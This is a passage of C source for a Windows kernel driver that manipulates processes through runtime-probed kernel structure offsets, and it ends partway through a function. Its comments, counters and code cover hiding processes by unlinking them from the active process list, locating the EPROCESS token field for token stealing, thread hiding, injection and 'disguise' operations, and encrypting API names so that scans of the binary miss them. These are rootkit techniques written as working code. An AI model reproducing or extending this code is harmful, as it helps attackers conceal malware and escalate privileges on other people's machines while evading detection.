/*
 * yghv_proc.c -- process and thread control on top of the derived offsets (9.591).
 *
 * WHAT THIS FILE IS
 *   One dispatch entry point, ten operations, no policy anywhere else. The
 *   IOCTL switch validates the buffer and calls here; every decision about
 *   WHAT may be done to WHICH process lives in this file so it can be read in
 *   one sitting.
 *
 * THE RULE EVERY OPERATION FOLLOWS
 *   Read the field through the derived offset table, never through a constant.
 *   A build where the probe failed has a zero offset, the accessor returns NULL,
 *   and the operation fails closed with a distinct status -- instead of writing
 *   a plausible-looking value into whatever happens to live at the hard-coded
 *   address on a different build.
 *
 * WHAT IS NOT IN THE OFFSET TABLE, AND WHY
 *   - DirectoryTableBase (KPROCESS+0x028): already used at control_device.c:500,
 *     :551, :569, :922 and in protect.c the same way. A convention, not a guess.
 *   - ETHREAD.ThreadListEntry / EPROCESS.ThreadListHead: PROBED at runtime by
 *     yghv_probe_thread_list(), because two unknowns make a constant pair
 *     useless -- a wrong pair still walks a valid list and returns nonsense.
 *   - EPROCESS.Token: probed by identity against PsReferencePrimaryToken().
 *
 * IRQL: PASSIVE_LEVEL everywhere. Handle-based work, pool allocation and the
 *   hidden-process restore table all need it, and the IOCTL dispatcher already
 *   runs there.
 */

#include <ntifs.h>
#include <stdint.h>

#include "common/yghv_proc.h"
#include "common/yghv_nt.h"
#include "common/control_ioctl.h"
#include "common/yghv_sig.h"
#include "common/yghv_obguard.h" /* 9.597: handle guard */
#include "common/yghv_obguard.h" /* 9.597: handle guard */
#include "common/yghv_str.h"
#include "common/yghv_strtab.h"
#include "debug.h"

/*
 * Not declared in the WDK 10.0.19041.0 km headers this tree builds against
 * (measured: km/ntddk.h has ZwTerminateProcess/ZwOpenProcess and
 * PsGetProcessExitStatus, ntifs.h has PsLookupProcessByProcessId and
 * PsReferencePrimaryToken, and NEITHER has these three).
 */
NTKERNELAPI NTSTATUS PsSuspendProcess(PEPROCESS Process);
NTKERNELAPI NTSTATUS PsResumeProcess(PEPROCESS Process);
NTKERNELAPI ULONG    PsGetThreadFreezeCount(PETHREAD Thread);

#define YGHV_PROC_TAG 'cPvG'

static volatile LONG64 g_proc_ops;
static volatile LONG64 g_proc_fails;
static volatile LONG64 g_proc_freezes;
static volatile LONG64 g_proc_thaws;
static volatile LONG64 g_proc_injects;
static volatile LONG64 g_proc_hides;
static volatile LONG64 g_proc_disguises;
static volatile LONG64 g_proc_steals;
static volatile LONG64 g_proc_terms;
static volatile LONG64 g_proc_forced;
static volatile LONG64 g_proc_events;

/*
 * PsGetProcessProtection resolved at init.
 *
 * It is NOT in the WDK headers this tree builds against (measured: absent from
 * both km/ntddk.h and km/ntifs.h), so there is nothing to link against -- and
 * the name must not appear as a literal either, because the string-encryption
 * gate greps the built image for every name in the table. Resolving it through
 * yghv_str_get_w() keeps the name encrypted in the binary AND gives op 2 an
 * independent read path: the accessor and the write share an offset, so only
 * the export can tell us the byte we wrote is the byte the kernel reads.
 */
typedef UCHAR (NTAPI *yghv_get_prot_fn)(PEPROCESS);
static yghv_get_prot_fn g_proc_get_prot;

/* ------------------------------------------------------------------ */
/* 9.620 -- process create/exit ring (op 15)                           */
/* ------------------------------------------------------------------ */
/*
 * WHY A RING AND NOT "ASK THE KERNEL"
 *
 * Windows reports process creation and destruction; it does not offer "give me
 * the last N". A caller that wants to see starts therefore has to either poll
 * the process list faster than processes start (it cannot) or have a routine
 * installed. This file installs one and keeps the last handful of events so a
 * user-mode caller can drain them at its own pace.
 *
 * TWO REGISTRATION PATHS, AND WHY BOTH ARE HERE
 *
 * The Ex variant is the one worth having: it fires with CreateInfo != NULL
 * BEFORE the process exists, so a caller can still veto the creation, and it
 * hands over ParentProcessId and the image name. MEASURED on this machine,
 * however, the Ex registration is refused with 0xC0000022 STATUS_ACCESS_DENIED
 * for a driver that is not Microsoft-signed -- the same status, for the same
 * class of reason, that op 10 hits on the Ob callbacks. So the basic variant is
 * registered instead and the answer says which one is live (out[2]).
 *
 * ORDER: an event is stamped with a sequence number while the lock is held, and
 * readers validate the stamp. A reader that falls behind a full lap sees a
 * mismatch and stops rather than reporting an older event as a newer one.
 */
#define YGHV_PROC_RING_SLOTS 32

typedef struct {
    uint64_t seq;       /* 0 = the slot was never written */
    ULONG    pid;
    ULONG    ppid;
    ULONG    create;    /* 1 create, 0 exit */
    ULONG    pad;
} yghv_proc_ring_t;

static KSPIN_LOCK      g_proc_notify_lock;
static int             g_proc_notify_ready;
static int             g_proc_notify_ex;     /* 1 = the Ex variant landed */
static uint64_t        g_proc_notify_seq;    /* guarded by the lock */
static yghv_proc_ring_t g_proc_ring[YGHV_PROC_RING_SLOTS];

static void yghv_proc_ring_push(ULONG pid, ULONG ppid, ULONG create)
{
    KIRQL old;
    uint64_t seq;
    yghv_proc_ring_t *slot;

    if (!g_proc_notify_ready) return;

    KeAcquireSpinLock(&g_proc_notify_lock, &old);
    seq = ++g_proc_notify_seq;
    slot = &g_proc_ring[(ULONG)(seq % YGHV_PROC_RING_SLOTS)];
    slot->pid    = pid;
    slot->ppid   = ppid;
    slot->create = create;
    slot->pad    = 0;
    slot->seq    = seq;              /* last: the stamp is what makes it valid */
    KeReleaseSpinLock(&g_proc_notify_lock, old);

    InterlockedIncrement64(&g_proc_events);
}

/*
 * 9.637 (P0-b): AN OBSERVER SLOT DIES WITH ITS PROCESS.
 *
 * mem_view keeps a CR3 per observer, and a CR3 is only meaningful while the
 * process that owns it is alive: after exit the number is handed to the next
 * process. The 9.636 probe measured exactly that failure -- to_alt kept climbing
 * (2400 hits) for an observer that had already exited. This notify is the one
 * place that knows a process is gone while its address space is still intact, so
 * the slot is released from here rather than from a poll.
 *
 * Local extern on purpose: yghv_proc.c is deliberately independent of the
 * view module's headers, and this is the only symbol it needs from it.
 */
extern int yghv_view_pid_exit(uint64_t pid);

/*
 * 9.663: the two callback addresses, so the integrity module can look for
 * them in the kernel's own tables. They are static functions here; handing
 * out the address is the smallest thing that lets another file ask "is this
 * registration still in the array" without duplicating the registration.
 */
/* Both are defined further down; the address is all this file needs. */
static VOID yghv_proc_notify_ex(PEPROCESS Process, HANDLE ProcessId,
                                PPS_CREATE_NOTIFY_INFO CreateInfo);
static VOID yghv_proc_thread_notify(HANDLE ProcessId, HANDLE ThreadId,
                                    BOOLEAN Create);
static VOID yghv_proc_image_notify(PUNICODE_STRING FullImageName, HANDLE ProcessId,
                                   PIMAGE_INFO ImageInfo);

uint64_t yghv_proc_notify_ex_addr(void)
{
    return (uint64_t)(ULONG_PTR)&yghv_proc_notify_ex;
}

uint64_t yghv_proc_notify_thread_addr(void)
{
    return (uint64_t)(ULONG_PTR)&yghv_proc_thread_notify;
}

/* 9.664: the load-image callback's address, so the integrity scan can look for
 * it in the kernel's own array the same way it looks for the other two. */
uint64_t yghv_proc_notify_image_addr(void)
{
    return (uint64_t)(ULONG_PTR)&yghv_proc_image_notify;
}

/*
 * 9.664 (roadmap 140): the load-image registration, and nothing more.
 *
 * The roadmap row is "image load callback"; the honest version of it is a
 * callback that EXISTS and is observable. So it counts and remembers, and it
 * deliberately does not parse FullImageName: that string is supplied by the
 * caller's context, and a driver that walks it on every image load is a driver
 * that can fault on every image load. The counter is what makes the callback
 * provable; the policy that will read it comes later.
 */
static volatile LONG64 g_image_events;
static volatile LONG64 g_image_pid;
static volatile LONG64 g_image_base;
static volatile LONG64 g_image_size;
static volatile LONG   g_image_notify_on;

static VOID yghv_proc_image_notify(PUNICODE_STRING FullImageName, HANDLE ProcessId,
                                   PIMAGE_INFO ImageInfo)
{
    UNREFERENCED_PARAMETER(FullImageName);

    InterlockedIncrement64(&g_image_events);
    if (ImageInfo) {
        InterlockedExchange64(&g_image_base, (LONG64)(ULONG_PTR)ImageInfo->ImageBase);
        InterlockedExchange64(&g_image_size, (LONG64)ImageInfo->ImageSize);
    }
    InterlockedExchange64(&g_image_pid, (LONG64)(ULONG_PTR)ProcessId);
}

int yghv_proc_image_stats(uint64_t *events, uint64_t *pid, uint64_t *base,
                          uint64_t *size)
{
    if (events) *events = (uint64_t)g_image_events;
    if (pid)    *pid    = (uint64_t)g_image_pid;
    if (base)   *base   = (uint64_t)g_image_base;
    if (size)   *size   = (uint64_t)g_image_size;
    return g_image_notify_on ? 1 : 0;
}

static VOID yghv_proc_notify_ex(PEPROCESS Process, HANDLE ProcessId,
                                PPS_CREATE_NOTIFY_INFO CreateInfo)
{
    ULONG pid = (ULONG)(ULONG_PTR)ProcessId;
    ULONG ppid = 0;
    ULONG create;

    create = CreateInfo ? 1u : 0u;
    if (CreateInfo) {
        ppid = (ULONG)(ULONG_PTR)CreateInfo->ParentProcessId;
    } else if (Process && YGHV_OFF_OK(YGHV_OFF_PPID)) {
        ppid = (ULONG)yghv_proc_inherited_pid(Process);
    }
    yghv_proc_ring_push(pid, ppid, create);
    if (!create)
        (void)yghv_view_pid_exit((uint64_t)pid);
}

static VOID yghv_proc_notify_basic(HANDLE ParentId, HANDLE ProcessId, BOOLEAN Create)
{
    yghv_proc_ring_push((ULONG)(ULONG_PTR)ProcessId,
                        (ULONG)(ULONG_PTR)ParentId,
                        Create ? 1u : 0u);
    if (!Create)
        (void)yghv_view_pid_exit((uint64_t)(ULONG_PTR)ProcessId);
}

static int yghv_proc_notify_on(void)
{
    NTSTATUS st;

    if (g_proc_notify_ready) return 1;

    KeInitializeSpinLock(&g_proc_notify_lock);
    RtlZeroMemory(g_proc_ring, sizeof(g_proc_ring));
    g_proc_notify_seq = 0;

    st = PsSetCreateProcessNotifyRoutineEx(yghv_proc_notify_ex, FALSE);
    yghv_trace_u64("proc: notify ex reg rc", (uint64_t)(ULONG)st);
    if (NT_SUCCESS(st)) {
        g_proc_notify_ex = 1;
    } else {
        st = PsSetCreateProcessNotifyRoutine(yghv_proc_notify_basic, FALSE);
        yghv_trace_u64("proc: notify basic reg rc", (uint64_t)(ULONG)st);
        if (!NT_SUCCESS(st)) {
            yghv_trace("proc: notify not installed - op 15 will answer 0");
            return 0;
        }
        g_proc_notify_ex = 0;
    }

    g_proc_notify_ready = 1;
    return 1;
}

/*
 * MUST run before the image unloads. A notify routine is called by address; a
 * routine still registered when the image goes away is the 0xCE this tree
 * already paid for once (see main.c and yghv_proc_thread_notify_off).
 */
static void yghv_proc_notify_off(void)
{
    if (!g_proc_notify_ready) return;
    g_proc_notify_ready = 0;
    if (g_proc_notify_ex) {
        (void)PsSetCreateProcessNotifyRoutineEx(yghv_proc_notify_ex, TRUE);
    } else {
        (void)PsSetCreateProcessNotifyRoutine(yghv_proc_notify_basic, TRUE);
    }
    g_proc_notify_ex = 0;
}

/*
 * Processes we unlinked from ActiveProcessLinks, so op 9 can put them back.
 * A relink needs the two pointers we overwrote; recomputing them from the
 * object is possible but assumes nothing else touched the list in between,
 * and the whole point of keeping this record is that we do not assume that.
 */
#define YGHV_PROC_MAX_HIDDEN 8

typedef struct {
    ULONG       pid;
    PLIST_ENTRY flink;      /* what our node pointed at */
    PLIST_ENTRY blink;      /* what pointed at our node */
    uint64_t    self;       /* was-valid marker (the EPROCESS address) */
    int         used;
} yghv_hidden_t;

static yghv_hidden_t g_proc_hidden[YGHV_PROC_MAX_HIDDEN];

/* ------------------------------------------------------------------ */
/* Safe reads                                                          */
/* ------------------------------------------------------------------ */

/*
 * Every probe below walks memory it did not allocate, so each access has to be
 * able to fail without taking the machine with it. Two rules the rest of this
 * file follows:
 *
 *   - one read per __try, never a loop inside one: MSVC rejects a continue
 *     that jumps out of a __try block, and a loop that aborts on the first bad
 *     page cannot tell a candidate that is wrong from a page that is unmapped.
 *   - a pointer has to be canonical before it is even tried, because a fault
 *     inside a handler that itself faults is a bugcheck.
 */
static int yghv_p_read64(uint64_t va, uint64_t *out)
{
    if (!out) return 0;
    if (va < 0xFFFF800000000000ULL) return 0;
    if ((va & 7) != 0) return 0;
    __try {
        *out = *(const volatile uint64_t *)va;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0;
    }
    return 1;
}

static int yghv_p_write64(uint64_t va, uint64_t value)
{
    if (va < 0xFFFF800000000000ULL) return 0;
    if ((va & 7) != 0) return 0;
    __try {
        *(volatile uint64_t *)va = value;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0;
    }
    return 1;
}

/* ------------------------------------------------------------------ */
/* Probes for the two structures that cannot be derived from an export */
/* ------------------------------------------------------------------ */

/*
 * ETHREAD.ThreadListEntry + EPROCESS.ThreadListHead, found together.
 *
 * WHY A PROBE AND NOT TWO CONSTANTS
 *   Two coupled unknowns. A constant pair is right for one build and then
 *   silently reads a neighbouring LIST_ENTRY -- which is also a valid
 *   doubly-linked list, so the walk "works" and returns nonsense threads that
 *   look plausible. Requiring the two to agree is what makes the pair provable.
 *
 * HOW
 *   Start from the CURRENT thread, whose EPROCESS we already hold. For each
 *   candidate ETHREAD offset E the two pointers at ETHREAD+E must form a
 *   consistent LIST_ENTRY: *(flink+8) == node, i.e. the next node's Blink
 *   points back at us. Then the object containing flink must be an ETHREAD
 *   whose already-derived thread_process field equals the current process --
 *   that check is what rejects a stray list that happens to be consistent,
 *   and it is why this probe must run AFTER yghv_offsets_init().
 *
 *   With E known the process side is one-dimensional: the head whose Flink
 *   minus E yields a thread of this process, and whose whole chain stays
 *   inside this process until it closes back on itself.
 *
 * Returns 1 and fills both offsets, or 0 and leaves them 0 (feature disabled).
 */
static int yghv_probe_thread_list(PEPROCESS proc, UINT16 *out_head, UINT16 *out_entry)
{
    uint64_t self = (uint64_t)(ULONG_PTR)PsGetCurrentThread();
    uint64_t want = (uint64_t)(ULONG_PTR)proc;
    uint32_t off, hits = 0;
    uint64_t entry = 0;
    /* 9.608: the candidate set must outlive the collection scope -- stage 2
     * searches the (candidate, head) pair space, so both loops need it. */
    uint32_t cand[32];
    uint32_t ncand = 0;

    if (!proc || !self || !out_head || !out_entry) return 0;
    if (g_yghv_off.thread_process == 0) return 0;

    /*
     * 9.608 -- STAGE 1 KEPT THE LAST CANDIDATE AND VALIDATED NONE.
     *
     * `entry = off; hits++;` runs for every offset that looks like a list
     * entry, so the value that survived was simply the LAST one scanned. On
     * this machine that was 0x640, which is not ETHREAD.ThreadListEntry.
     * Stage 2 then tried to recover EPROCESS addresses as cur - 0x640 +
     * thread_process, landed on garbage, and failed on the very first node
     * (measured: probe1 ok=0 seen=0, stage2 valid=0).
     *
     * The two offsets are a JOINT unknown: you cannot check head without a
     * correct entry, and you cannot check entry without walking a chain. The
     * fix is to search the pair, not to search them in sequence.
     *
     * `candidates[]` collects every offset that passes the local consistency
     * test; stage 2 then tries every (candidate, head) combination and keeps
     * the one whose chain validates end to end.
     */
    {
    for (off = 0x100; off < 0x900; off += 8) {
        uint64_t node = self + off;
        uint64_t flink, blink, back, tproc, next;

        if (!yghv_p_read64(node, &flink)) continue;
        if (!yghv_p_read64(node + 8, &blink)) continue;
        if (flink < 0xFFFF800000000000ULL) continue;
        if (blink < 0xFFFF800000000000ULL) continue;
        if (!yghv_p_read64(flink + 8, &back)) continue;
        if (back != node) continue;                 /* not doubly consistent */

        next = flink - off;
        if (next < 0xFFFF800000000000ULL) continue;
        if (!yghv_p_read64(next + g_yghv_off.thread_process, &tproc)) continue;
        if (tproc != want) continue;                /* not a thread of ours */

        if (ncand < 32) cand[ncand++] = off;        /* COLLECT, do not overwrite */
        hits++;
    }
    }   /* end of the candidate-collection scope */

    /*
     * 9.608: report the count instead of LOG_INFO-ing it into nothing.
     *
     * LOG_INFO compiles to ((void)0) without YGHV_DEBUG_LOG, so "found %u
     * candidates, refusing" has never been visible in any shipped build -- the
     * one number that says whether the probe found 0, 1 or 12 candidates was
     * discarded every time. That is the same defect as the OB status and the
     * snapshot count: the observation existed and went nowhere.
     */
    {
        char d[64];
        int k = 0;
        const char *tag = "proc: tlist probe hits=";
        char rv[12];
        int n = 0;
        UINT32 v = hits;
        while (*tag && k < 40) d[k++] = *tag++;
        if (v == 0) rv[n++] = '0';
        while (v > 0 && n < 10) { rv[n++] = (char)('0' + (v % 10)); v /= 10; }
        while (n > 0) d[k++] = rv[--n];
        d[k++] = ' ';
        d[k++] = 'e'; d[k++] = '=';
        n = 0;
        v = (UINT32)entry;
        if (v == 0) rv[n++] = '0';
        while (v > 0 && n < 10) { rv[n++] = (char)('0' + (v % 10)); v /= 10; }
        while (n > 0) d[k++] = rv[--n];
        d[k] = 0;
        yghv_trace(d);
    }

    /*
     * 9.608 -- THE UNIQUENESS TEST WAS ON THE WRONG STAGE.
     *
     * Stage 1 asked "how many ETHREAD offsets E satisfy *(*(self+E)+8) ==
     * self+E". Measured answer on this machine: 15. It refused, because the
     * rule was `hits != 1 -> return 0`, and stage 2 -- the actual discriminator
     * -- therefore NEVER RAN in any shipped build. ThreadListEntry stayed 0,
     * YGHV_OFF_TLIST was never set, and op7 (thread enumerate) and op14 (thread
     * hide) both answered STATUS_NOT_IMPLEMENTED for the life of the feature.
     *
     * 15 is the expected number, not a red flag: an ETHREAD carries many
     * LIST_ENTRY fields (the thread list entry, both APC queues, the mutex and
     * IRP lists, rundown lists) and every one of them is internally consistent
     * and passes a doubly-linked check. Demanding one is demanding that the
     * structure hold a single list.
     *
     * The real discriminator is stage 2, and this file already says so: walk
     * the PROCESS thread chain and require every node to resolve to a thread
     * whose thread_process equals this process. An APC queue contains APCs, not
     * ETHREADs, so cur - entry + thread_process lands on garbage and fails.
     *
     * So the two stages are merged: for each candidate E, run the chain walk.
     * Accept if exactly one E validates. If several do, the answer is genuinely
     * ambiguous and refusing is correct.
     *
     * This is the same shape as ActiveProcessLinks, where a uniqueness
     * requirement on the wrong stage rejected a correct offset for months.
     */
    if (ncand == 0) {
        LOG_INFO("proc: ThreadListEntry probe found no candidate, refusing");
        return 0;
    }

    /*
     * STAGE 2, as a JOINT search: every (entryCand, headOff) pair is walked and
     * the pair whose chain validates end to end is the answer.
     *
     * A single valid pair is required. Two would mean the machine really does
     * present two indistinguishable thread rings, in which case refusing is the
     * honest outcome.
     */
    {
        uint32_t valid = 0;
        uint32_t validHead = 0;
        uint32_t validEntry = 0;
        uint32_t ci;

        for (ci = 0; ci < ncand; ci++) {
            uint64_t entryTry = cand[ci];

        for (off = 0x100; off < 0x900; off += 8) {
            uint64_t head = (uint64_t)(ULONG_PTR)proc + off;
            uint64_t prev = head, cur = 0;
            uint32_t seen = 0;
            int ok = 1;

            if (!yghv_p_read64(head, &cur)) continue;

            while (seen < 0x1000) {
                uint64_t flink = 0, blink = 0, tproc = 0;

                if (cur == head) break;                 /* circle closed */
                if (cur < 0xFFFF800000000000ULL) { ok = 0; break; }
                if (!yghv_p_read64(cur + 8, &blink)) { ok = 0; break; }
                if (blink != prev) { ok = 0; break; }   /* not doubly linked */
                if (!yghv_p_read64(cur - entryTry + g_yghv_off.thread_process, &tproc)) { ok = 0; break; }
                if (tproc != want) { ok = 0; break; }   /* left this process */

                seen++;
                prev = cur;
                if (!yghv_p_read64(cur, &flink)) { ok = 0; break; }
                cur = flink;
            }

            /* A real process has at least one thread, and the chain closes. */
            if (ok && seen >= 1 && cur == head) {
                valid++;
                validHead  = off;
                validEntry = (uint32_t)entryTry;
            }
        }                       /* for (off) */
            if (valid > 1) break;
        }                       /* for (ci) */

        if (valid != 1) {
            /* 9.608: trace the count -- LOG_INFO is a no-op in shipping builds. */
            char d2[48];
            int k2 = 0;
            const char *t2 = "proc: tlist stage2 valid=";
            char rv2[12];
            int n2 = 0;
            UINT32 v2 = valid;
            while (*t2 && k2 < 30) d2[k2++] = *t2++;
            if (v2 == 0) rv2[n2++] = '0';
            while (v2 > 0 && n2 < 10) { rv2[n2++] = (char)('0' + (v2 % 10)); v2 /= 10; }
            while (n2 > 0) d2[k2++] = rv2[--n2];
            d2[k2] = 0;
            yghv_trace(d2);
            LOG_INFO("proc: thread list probe had %u valid offsets, refusing", valid);
            return 0;
        }

        *out_head  = (UINT16)validHead;
        *out_entry = (UINT16)validEntry;
        return 1;
    }
}

/*
 * EPROCESS.Token, an EX_FAST_REF.
 *
 * WHY NOT DERIVE IT FROM AN EXPORT
 *   No export returns the token's offset. PsReferencePrimaryToken is a whole
 *   C function, so yghv_accessor.h cannot decode a displacement out of it --
 *   and the obvious instruction inside it (lea rsi,[rcx+0x4B8]) is the
 *   fast-ref cache address, not the field.
 *
 * HOW
 *   Take a real reference to the System process's token, mask the low bits
 *   (EX_FAST_REF packs a count there), then look for exactly one field in the
 *   object that matches once masked. More than one match means the object has
 *   a second pointer to the same token and we cannot tell them apart, so the
 *   feature turns itself off rather than picking one.
 *
 *   This probe can only compare the System process against itself, which is a
 *   weak claim -- so op 8 re-checks the field on every use by referencing the
 *   target's token and confirming the masked values agree.
 */
static int yghv_probe_token(PEPROCESS sys, UINT16 *out_off)
{
    PVOID tok;
    uint64_t want, found = 0;
    uint32_t off, hits = 0;

    if (!sys || !out_off) return 0;

    tok = PsReferencePrimaryToken(sys);
    if (!tok) return 0;

    want = (uint64_t)(ULONG_PTR)tok & ~(uint64_t)0xF;
    if (want < 0xFFFF800000000000ULL) {
        PsDereferencePrimaryToken(tok);
        return 0;
    }

    for (off = 0x100; off < 0x900; off += 8) {
        uint64_t v = 0;
        if (!yghv_p_read64((uint64_t)(ULONG_PTR)sys + off, &v)) continue;
        if ((v & ~(uint64_t)0xF) == want) {
            found = off;
            hits++;
        }
    }

    PsDereferencePrimaryToken(tok);

    if (hits != 1) {
        LOG_INFO("proc: token probe found %u candidates, refusing", hits);
        return 0;
    }

    *out_off = (UINT16)found;
    return 1;
}

/* ------------------------------------------------------------------ */
/* Small helpers                                                       */
/* ------------------------------------------------------------------ */

/* A process object is usable when its pid field reads as a sane pid. */
/*
 * 9.608 -- THIS FILTER WAS HIDING THE WHOLE PROCESS LIST.
 *
 * It rejected any object whose pid read above 0x100000. On the measured machine
 * the largest real pid is 18404, so the bound looks generous -- and yet the
 * snapshot returned ZERO processes while the links probe walked 188 nodes with
 * the same offset. The difference is what each is reading:
 *
 *   the probe reads cand + pid_off where cand is derived from a Flink it just
 *   validated as doubly-linked;
 *
 *   this filter reads p + pid_off for whatever the walk handed it.
 *
 * A walk that starts at the system process enters the ring at one node and
 * follows Flink; every node IS an EPROCESS, so the pid must be plausible. If it
 * is not, the read failed -- but "the read failed" is not the same claim as
 * "this object is not a process", and treating them alike silently emptied the
 * list.
 *
 * The bound is kept as a sanity gate for the pid VALUE (it is what makes
 * PsLookupProcessByProcessId results trustworthy), but it no longer drops the
 * entry: a node with an implausible pid is reported with pid 0 instead, so the
 * caller can see 188 entries and 3 unknown pids rather than 0 entries and no
 * information. Reporting is the point; the caller can filter.
 */
static int yghv_proc_sane(PEPROCESS p)
{
    if (!p) return 0;
    if (!YGHV_OFF_OK(YGHV_OFF_PID)) return 0;
    return 1;
}

static int yghv_proc_is_hidden(ULONG pid)
{
    int i;
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN; i++) {
        if (g_proc_hidden[i].used && g_proc_hidden[i].pid == pid) return 1;
    }
    return 0;
}

/*
 * Fill one 4-qword entry. The protection byte is read through the derived
 * accessor, and the suspended bit is only set when caller passed want_state
 * (walking threads for 120 processes in one ioctl would be a denial of service
 * against ourselves).
 */
static void yghv_proc_fill_entry(UINT64 *e, PEPROCESS p, int want_state)
{
    UCHAR *prot = yghv_proc_protection(p);
    UCHAR byte = prot ? *prot : 0;
    char *name = yghv_proc_image_name(p);
    PVOID *base = yghv_proc_base_slot(p);
    UINT64 flags = 0;

    if (YGHV_OFF_OK(YGHV_OFF_PID)) flags |= 0x4;
    if (name) flags |= 0x8;
    if (yghv_proc_is_hidden((ULONG)yghv_proc_id(p))) flags |= 0x1;

    /*
     * want_state asks for the suspended bit. It is deliberately not computed
     * here: the only export-backed way to answer it is PsGetThreadFreezeCount
     * per thread, and the snapshot walk would then cost a thread list walk per
     * process. Op 1 (single process) answers it by handing the client the
     * thread list; the snapshot leaves bit1 clear rather than guessing from an
     * EPROCESS flag layout this tree has not probed.
     */
    (void)want_state;

    e[0] = (UINT64)yghv_proc_id(p) | ((UINT64)yghv_proc_inherited_pid(p) << 32);
    e[1] = (UINT64)byte
         | ((UINT64)((byte >> 4) & 0xF) << 8)     /* signer */
         | ((UINT64)(byte & 0x7) << 16)           /* type */
         | ((UINT64)((byte >> 3) & 0x1) << 24)    /* audit */
         | ((UINT64)yghv_proc_exit_status(p) << 32);
    e[2] = base ? (UINT64)*base : 0;
    e[3] = flags;
}

/* Copy up to 15 chars of the image name, NUL padded. */
static void yghv_proc_copy_name(char *dst, const char *src)
{
    int i;
    for (i = 0; i < 15; i++) {
        dst[i] = (src && src[i]) ? src[i] : 0;
        if (!src || !src[i]) break;
    }
    for (; i < 16; i++) dst[i] = 0;
}

/* ------------------------------------------------------------------ */
/* Operations                                                          */
/* ------------------------------------------------------------------ */

/* op 0: walk ActiveProcessLinks into the output buffer. */
/*
 * 9.692 -- the active process list as pids.
 *
 * Same walk, same sanity gate, same __try: what differs is the reply shape. The
 * snapshot answers "tell me about every process" and is bounded by the caller's
 * buffer; this answers "which address spaces exist" and is bounded by a
 * constant, because the caller (a reverse page lookup) has its own budget and
 * cannot know the process count in advance.
 *
 * The node ceiling is not about cost -- a walk of a doubly-linked ring is
 * cheap -- it is about what a WRONG ring looks like: an entry chain that never
 * returns to its head would otherwise spin inside an ioctl at PASSIVE_LEVEL with
 * the driver's device lock held. 4096 nodes is far beyond any measured machine
 * (188 on the reference box) and far below "forever".
 */
#define YGHV_PROC_ENUM_WALK 4096u
#define YGHV_PROC_ENUM_PID_MAX 0x100000u

int yghv_proc_pids(uint64_t *pids, uint32_t max, uint32_t *walked_out) {
    PEPROCESS sysProc;
    PLIST_ENTRY head, cur;
    uint32_t count = 0;
    uint32_t walked = 0;

    if (walked_out) *walked_out = 0;
    if (!pids || max == 0) return 0;
    if (!YGHV_OFF_OK(YGHV_OFF_PID) || g_yghv_off.active_process_links == 0) return 0;

    sysProc = yghv_offsets_system_process();
    if (!sysProc) return 0;

    __try {
        head = (PLIST_ENTRY)((PUCHAR)sysProc + g_yghv_off.active_process_links);
        cur = head->Flink;

        while (cur != head && count < max && walked < YGHV_PROC_ENUM_WALK) {
            PEPROCESS p = yghv_proc_from_links(cur);
            ULONG_PTR pid;

            walked++;
            pid = yghv_proc_id(p);
            if (pid != 0 && pid < YGHV_PROC_ENUM_PID_MAX)
                pids[count++] = (uint64_t)pid;
            cur = cur->Flink;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        /* A torn ring is not a reason to lose the pids already collected: the
         * caller compares pids against a table scan and can act on a partial
         * list, but it cannot act on a failed call. */
        if (walked_out) *walked_out = walked;
        return (int)count;
    }

    if (walked_out) *walked_out = walked;
    return (int)count;
}

static NTSTATUS yghv_proc_snapshot(UINT64 *out, ULONG out_len, ULONG max_entries)
{
    PLIST_ENTRY head, cur;
    UINT64 *e = out + YGHV_PROC_HDR_QWORDS;
    ULONG count = 0, cap;

    if (!YGHV_OFF_OK(YGHV_OFF_PID) || g_yghv_off.active_process_links == 0)
        return STATUS_NOT_IMPLEMENTED;

    if (max_entries == 0 || max_entries > YGHV_PROC_MAX_ENTRIES)
        max_entries = YGHV_PROC_MAX_ENTRIES;
    if (max_entries > YGHV_PROC_MAX_THREADS) max_entries = YGHV_PROC_MAX_THREADS;

    /* Never write past the buffer the client actually gave us. */
    cap = (out_len - YGHV_PROC_HDR_QWORDS * 8) / (YGHV_PROC_ENTRY_QWORDS * 8);
    if (max_entries > cap) max_entries = cap;
    if (cap == 0) return STATUS_BUFFER_TOO_SMALL;

    /*
     * 9.608 diagnostic: the walk answered "success" with count=0, which has
     * three distinct causes -- the base pointer is wrong, the first Flink is
     * not a list entry, or every node fails yghv_proc_sane(). Reporting the
     * first node's raw pid and its sanity verdict separates them.
     */
    {
        UINT64 traced = 0, sane = 0, firstPid = 0, hops2 = 0;
        __try {
            PLIST_ENTRY h0 = (PLIST_ENTRY)((PUCHAR)PsGetCurrentProcess() +
                                           g_yghv_off.active_process_links);
            PLIST_ENTRY c0 = h0->Flink;
            /*
             * 9.608: PsGetCurrentProcess() gives a PEPROCESS, and
             * +active_process_links is a LIST_ENTRY field whose Flink lives at
             * offset 0. c0 == h0 therefore means "this node is the only member",
             * which cannot be true for the real process list -- so it means the
             * base pointer is wrong, not that the machine has one process.
             *
             * The probe derived off=0x448 from PsInitialSystemProcess and walked
             * 188 nodes with it, so the OFFSET is right. If the same offset off
             * a different PEPROCESS gives a self-referential list, the remaining
             * difference is WHICH object we started from. Record both pointers so
             * the next step is evidence rather than another guess.
             */
            {
                char dbg2[80];
                int k2 = 0;
                const char *t2 = "snap2: cur=";
                UINT64 v2 = (UINT64)PsGetCurrentProcess();
                char rev2[24]; int n2 = 0;
                while (*t2 && k2 < 70) dbg2[k2++] = *t2++;
                if (v2 == 0) rev2[n2++] = '0';
                while (v2 > 0 && n2 < 20) { rev2[n2++] = (char)('0' + (v2 % 0xA)); v2 /= 0xA; }
                while (n2 > 0) dbg2[k2++] = rev2[--n2];
                dbg2[k2] = 0;
                yghv_trace(dbg2);
            }
            if (c0 && c0 != h0) {
                PEPROCESS p0 = yghv_proc_from_links(c0);
                firstPid = (UINT64)yghv_proc_id(p0);
                sane = (UINT64)yghv_proc_sane(p0);
                /* Count how many are sane in the first 16 nodes. */
                while (c0 && c0 != h0 && hops2 < 16) {
                    PEPROCESS pn = yghv_proc_from_links(c0);
                    traced++;
                    if (yghv_proc_sane(pn)) sane++;
                    c0 = c0->Flink;
                    hops2++;
                }
            }
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            traced = 0xDEAD;
        }
        {
            char dbg[100];
            char rev[24];
            int k = 0;
            int f, n;
            UINT64 v;
            const char *tag = "snap: traced= sane= firstpid=";

            while (*tag && k < 90) dbg[k++] = *tag++;
